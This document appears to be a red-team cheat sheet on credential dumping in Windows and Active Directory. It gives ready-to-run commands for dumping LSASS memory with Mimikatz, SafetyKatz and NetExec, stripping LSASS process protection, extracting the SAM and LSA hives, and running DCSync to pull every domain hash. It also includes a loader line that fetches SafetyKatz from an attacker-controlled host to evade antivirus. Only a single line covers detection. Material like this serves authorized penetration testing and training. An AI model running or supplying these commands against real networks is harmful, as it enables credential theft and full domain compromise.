# Credential Dumping (LSASS, SAM, NTDS, DCSync)

Extract credentials from local memory/registry hives or replicate the entire Active Directory database via `MS-DRSR`.

---

## 1. LSASS Memory Extraction

LSASS (`lsass.exe`) holds NTLM hashes (`msv`), Kerberos tickets & AES keys (`ekeys`/`tickets`), DPAPI master keys, and WDigest plaintext (if enabled).

{% tabs %}
{% tab title="Windows (SafetyKatz / Loader)" %}
```cmd
# Direct SafetyKatz execution (in-memory minidump + parse)
SafetyKatz.exe "sekurlsa::ekeys" "exit"
SafetyKatz.exe "sekurlsa::logonpasswords" "exit"
SafetyKatz.exe "sekurlsa::tickets" "exit"

# Via reflective PE Loader (AMSI & AV evasion)
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "sekurlsa::ekeys" "exit"
C:\AD\Tools\Loader.exe -path http://<ATTACKER_IP>/SafetyKatz.exe -args "sekurlsa::logonpasswords" "exit"
```
{% endtab %}
{% tab title="Windows (Mimikatz / ProcDump)" %}
```cmd
# Mimikatz direct
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "sekurlsa::ekeys" "exit"

# ProcDump + offline parse
procdump.exe -accepteula -ma lsass.exe C:\AD\Tools\lsass.dmp
```
```text
# Parse offline dump in Mimikatz
sekurlsa::minidump C:\AD\Tools\lsass.dmp
sekurlsa::logonpasswords
```
{% endtab %}
{% tab title="Linux (NetExec / pypykatz)" %}
```bash
# Remote LSASS dump via NetExec module (lsassy / nanodump)
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M lsassy
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M nanodump

# Parse downloaded lsass.dmp offline on Linux
pypykatz lsa minidump lsass.dmp
```
{% endtab %}
{% endtabs %}

### Bypassing LSASS PPL (`0x00000005 ACCESS DENIED`)
If LSA Protection (Protected Process Light) is enabled, remove the protection bit via Mimikatz's kernel driver (`mimidrv.sys`) or pivot to non-LSASS techniques:

```text
mimikatz # privilege::debug
mimikatz # !drv::install C:\AD\Tools\mimidrv.sys
mimikatz # !processprotect /process:lsass.exe /remove
mimikatz # sekurlsa::logonpasswords
```

---

## 2. SAM, SYSTEM & LSA Secrets

{% tabs %}
{% tab title="Windows (VSS / Reg)" %}
```cmd
# Save hives directly (requires SYSTEM / Local Admin)
reg save HKLM\SAM C:\AD\Tools\SAM
reg save HKLM\SYSTEM C:\AD\Tools\SYSTEM
reg save HKLM\SECURITY C:\AD\Tools\SECURITY

# Or via Volume Shadow Copy
wmic shadowcopy call create Volume='C:\'
vssadmin list shadows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\AD\Tools\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\AD\Tools\SYSTEM
```
{% endtab %}
{% tab title="Linux (NetExec / Impacket)" %}
```bash
# Live remote dump
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --sam --lsa

# Offline parse of extracted hives
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
```
{% endtab %}
{% endtabs %}

---

## 3. DCSync & `ntds.dit`

DCSync abuses `MS-DRSR` (`GetNCChanges`) to pull password hashes and Kerberos keys directly from a DC.

### Prerequisites
Account must hold **both** `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` on the Domain Head (default for Domain Admins, Enterprise Admins, DCs).

{% tabs %}
{% tab title="Windows (Mimikatz / SafetyKatz)" %}
```text
lsadump::dcsync /user:<DOMAIN_SHORT>\krbtgt
lsadump::dcsync /user:<DOMAIN_SHORT>\Administrator
lsadump::dcsync /all /csv
```
```cmd
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::dcsync /user:<DOMAIN_SHORT>\krbtgt" "exit"
```
{% endtab %}
{% tab title="Linux (Impacket / NetExec)" %}
```bash
# Full DC dump (NTDS via DRSUAPI)
impacket-secretsdump <DOMAIN>/<USER>:'<PASSWORD>'@<DC_IP> -just-dc-ntlm

# Dump specific user (e.g. krbtgt) with NTLM hash or Kerberos ticket
impacket-secretsdump <DOMAIN>/<USER>@<DC_IP> -hashes :<NTLM_HASH> -just-dc-user krbtgt
impacket-secretsdump <DOMAIN>/<USER>@<DC> -k -no-pass -just-dc-user krbtgt

# Via NetExec
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --ntds
```
{% endtab %}
{% endtabs %}

**Detection:** Event ID `4662` on the DC (`DS-Replication-Get-Changes-All` GUID `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`), MDI DCSync alert.

